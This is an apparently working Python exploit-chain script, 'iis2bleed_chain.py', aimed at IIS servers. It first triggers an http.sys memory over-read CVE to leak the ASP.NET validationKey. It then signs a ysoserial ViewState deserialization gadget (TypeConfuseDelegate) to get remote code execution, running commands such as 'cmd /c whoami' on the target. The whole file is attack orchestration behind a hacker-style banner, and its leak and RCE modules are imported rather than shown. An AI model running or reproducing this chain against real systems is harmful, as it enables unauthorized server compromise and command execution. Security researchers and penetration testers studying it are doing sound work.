#!/usr/bin/env python3
# /// script
# requires-python = ">=3.9"
# dependencies = ["h2"]
# ///
"""iis2bleed chain - leak the machineKey first, then use it.

Stage 1 runs the http.sys over-read (the CVE) and extracts a validationKey
from the disclosed memory. Stage 2 runs only when stage 1 produced a key:
preflight against the live page, signed ViewState gadget, delivery, proof.

A key you already hold is not an exploit of the leak; --allow-supplied-key
runs the gadget stage anyway and labels it as supplied.

Usage:
    iis2bleed_chain.py https://host/app/ --page /app/page.aspx \
        --vehicle /app/logo.png --file web.config \
        --ysoserial-cmd "<cmd>" --command "cmd /c whoami" --proof-cmd "<proof>"

Exit status: 0 when the RCE proof passed, 1 otherwise.
"""

import argparse
import os
import sys
from argparse import Namespace

import iis2bleed_core as core
import iis2bleed_rce as rce
import iis2bleed_universal as leak

BANNER = r"""
 ██▓ ██▓  ██████ ▄▄▄█████▓ ▒█████   ▄▄▄▄    ██▓    ▓█████ ▓█████ ▓█████▄ 
▓██▒▓██▒▒██    ▒ ▓  ██▒ ▓▒▒██▒  ██▒▓█████▄ ▓██▒    ▓█   ▀ ▓█   ▀ ▒██▀ ██▌
▒██▒▒██▒░ ▓██▄   ▒ ▓██░ ▒░▒██░  ██▒▒██▒ ▄██▒██░    ▒███   ▒███   ░██   █▌
░██░░██░  ▒   ██▒░ ▓██▓ ░ ▒██   ██░▒██░█▀  ▒██░    ▒▓█  ▄ ▒▓█  ▄ ░▓█▄   ▌
░██░░██░▒██████▒▒  ▒██▒ ░ ░ ████▓▒░░▓█  ▀█▓░██████▒░▒████▒░▒████▒░▒████▓ 
░▓  ░▓  ▒ ▒▓▒ ▒ ░  ▒ ░░   ░ ▒░▒░▒░ ░▒▓███▀▒░ ▒░▓  ░░░ ▒░ ░░░ ▒░ ░ ▒▒▓  ▒ 
 ▒ ░ ▒ ░░ ░▒  ░ ░    ░      ░ ▒ ▒░ ▒░▒   ░ ░ ░ ▒  ░ ░ ░  ░ ░ ░  ░ ░ ▒  ▒ 
 ▒ ░ ▒ ░░  ░  ░    ░      ░ ░ ░ ▒   ░    ░   ░ ░      ░      ░    ░ ░  ░ 
 ░   ░        ░               ░ ░   ░          ░  ░   ░  ░   ░  ░   ░    
                                         ░                        ░
"""


def print_banner():
    text = BANNER
    if sys.stdout.isatty():
        text = "\033[31m" + text + "\033[0m"
    print(text)


def log(msg):
    print(msg, flush=True)


def leak_namespace(args):
    return Namespace(
        probe=False, vehicle=args.vehicle, no_crawl=True,
        json=args.leak_json, verify_page=None,
        timeout=args.timeout, insecure=args.insecure, max_body=args.max_body,
        files=args.file, file=None, expect=None,
        n_sweep=args.n_sweep, n_max=args.n_max, verbose=args.verbose,
        save_leak=None,
    )


def stage_leak(args):
    log(f"[*] Stage 1 - leak: {args.leak_url}")
    result, _code = leak.run_target(args.leak_url, leak_namespace(args))
    keys = (result.get("leaks") or {}).get("validationKey") or []
    return result, keys


def stage_rce(args, key, provenance):
    from urllib.parse import urlsplit
    parsed = urlsplit(args.rce_url if "//" in args.rce_url
                      else "//" + args.rce_url, scheme="https")
    origin = f"{parsed.scheme}://{parsed.netloc}"
    page = args.page if args.page.startswith("/") else "/" + args.page
    target = origin + page
    rce_args = Namespace(
        target=target, from_leak=None, validation_key=key, generator=None,
        command=args.command, gadget=args.gadget,
        upayload=args.upayload, upayload_file=args.upayload_file,
        ysoserial=args.ysoserial,
        ysoserial_cmd=args.ysoserial_cmd, proof_cmd=args.proof_cmd,
        proof_retries=args.proof_retries, proof_delay=args.proof_delay,
        insecure=args.insecure, timeout=args.timeout,
        force=args.force, dry_run=False,
    )
    log(f"\n[*] Stage 2 - RCE: {target}")
    return rce.run(rce_args, key, provenance)


def main():
    print_banner()
    parser = argparse.ArgumentParser(
        description="iis2bleed chain: leak the key, then use it.")
    parser.add_argument("leak_url", help="leak-stage target")
    parser.add_argument("--rce-url", help="RCE-stage target (default: leak-url)")
    parser.add_argument("--page", default="/iis2bleed/app.aspx")
    parser.add_argument("--vehicle")
    parser.add_argument("--file", default="web.config")
    parser.add_argument("--leak-json", default="chain_leak.json")
    parser.add_argument("--allow-supplied-key", metavar="HEX",
                        help="skip the leak and use this key (labelled)")
    parser.add_argument("--command", default="cmd /c whoami")
    parser.add_argument("--gadget", default="TypeConfuseDelegate")
    parser.add_argument("--ysoserial")
    parser.add_argument("--ysoserial-cmd")
    parser.add_argument("--upayload")
    parser.add_argument("--upayload-file")
    parser.add_argument("--proof-cmd")
    parser.add_argument("--proof-retries", type=int, default=6)
    parser.add_argument("--proof-delay", type=float, default=2.0)
    parser.add_argument("--n-sweep", metavar="N[,N...]")
    parser.add_argument("--n-max", type=int)
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--max-body", type=int, default=1024 * 1024)
    parser.add_argument("--verbose", action="store_true")
    parser.add_argument("--force", action="store_true")
    parser.add_argument("--insecure", action="store_true")
    args = parser.parse_args()
    if args.n_sweep:
        args.n_sweep = [int(x) for x in args.n_sweep.replace(" ", "").split(",") if x]
    if not args.rce_url:
        args.rce_url = args.leak_url

    if args.allow_supplied_key:
        return stage_rce(args, args.allow_supplied_key,
                         "supplied (--allow-supplied-key)")

    _result, keys = stage_leak(args)
    if not keys:
        log("\n[-] Stage 1 produced no validationKey. The CVE was not "
            "observed, so there is nothing to exploit.")
        log("    (A key you already hold is not an exploit of the leak; pass "
            "--allow-supplied-key to run the gadget stage anyway.)")
        return 1
    log(f"[!] Leaked validationKey: {keys[0][:16]}...")
    return stage_rce(args, keys[0], f"leaked ({args.leak_json})")


if __name__ == "__main__":
    sys.exit(main())
